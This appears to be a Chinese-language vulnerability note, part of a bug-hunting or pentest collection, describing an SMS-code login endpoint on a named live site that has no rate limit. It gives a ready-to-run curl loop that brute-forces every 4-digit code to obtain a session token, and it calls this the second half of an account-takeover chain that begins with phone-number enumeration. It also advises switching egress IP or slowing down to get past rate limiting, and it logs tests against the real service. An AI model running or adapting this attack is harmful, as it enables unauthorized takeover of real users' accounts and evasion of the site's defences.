# ai.keledge.com 短信验证码登录接口无频率限制 → 暴力枚举验证码（账号接管链后半段）

## 漏洞点
POST https://ai.keledge.com/api/v1/auth/login/sms
对同一已注册手机号连续 30+ 次错误验证码请求均即时返回「验证码错误」，
无 429 / 无锁定 / 无冷却，验证码固定 4 位 → 可在验证码有效期内暴力枚举。

## 前置条件
1. 已知一个已注册手机号（用 /api/v1/auth/sms/send type=1 枚举注册态，见条目 keledge-ai-auth-sms-send-phone-enum-oracle-no-ratelimit）
2. 无需任何登录态 / Cookie / Token / 签名
3. 需先触发一次真实发码，拿到 4 位验证码进入有效窗口（通常 5 分钟）

## 请求 / 命令

单次校验（错误码对照）：
```bash
curl -sk 'https://ai.keledge.com/api/v1/auth/login/sms' \
  -H 'Content-Type: application/json' \
  -d '{"phone":"13800138000","code":"0000"}'
# → HTTP 422 {"code":4001,"message":"验证码错误","data":null}
```

爆破（循环 0000..9999，命中时返回非 4001，通常 code=200 且 data 含 token）：
```bash
for i in $(seq -w 0 9999); do
  r=$(curl -sk 'https://ai.keledge.com/api/v1/auth/login/sms' \
    -H 'Content-Type: application/json' \
    -d "{\"phone\":\"13800138000\",\"code\":\"$i\"}")
  echo "$r" | grep -q '"code":4001' || { echo "HIT: $i => $r"; break; }
done
```

## 判据
- 错误验证码 → HTTP 422 {"code":4001,"message":"验证码错误","data":null}（固定文案）
- 连续 31 次错误（code 0000..0030）无任何 429 / 锁定 / 冷却，响应即时返回 → 无频率限制
- 空 code → 422 data.errors=[{"type":"string_too_short","loc":["body","code"],"msg":"String should have at least 4 characters"}] → 验证码最小 4 位
- 正确码命中 → 返回 code=200（data 含 token / 用户信息）

## 失败时的常见原因
- 手机号未注册：返回文案与「验证码错误」不同（会先提示注册态，先确认 /sms/send 返回「该手机已注册」）
- 超过验证码有效期：发码后 5 分钟窗口内完成爆破（4 位 = 10000 种，实测无频控下可秒级跑完）
- 出现 429 / 锁定：说明已加频控，需换出口 IP 或降速
- 真实验证码尚未下发：先用 /auth/sms/send 触发发码再爆破

## 实测证据（2026-11-11）
对 phone=13800138000 连发 code=0000,0001,...,0030（31 次）：
```
0000 => {"code":4001,"message":"验证码错误","data":null}
0001 => {"code":4001,"message":"验证码错误","data":null}
...(0002~0030 全部同文案，无任何 429/锁定/冷却)
```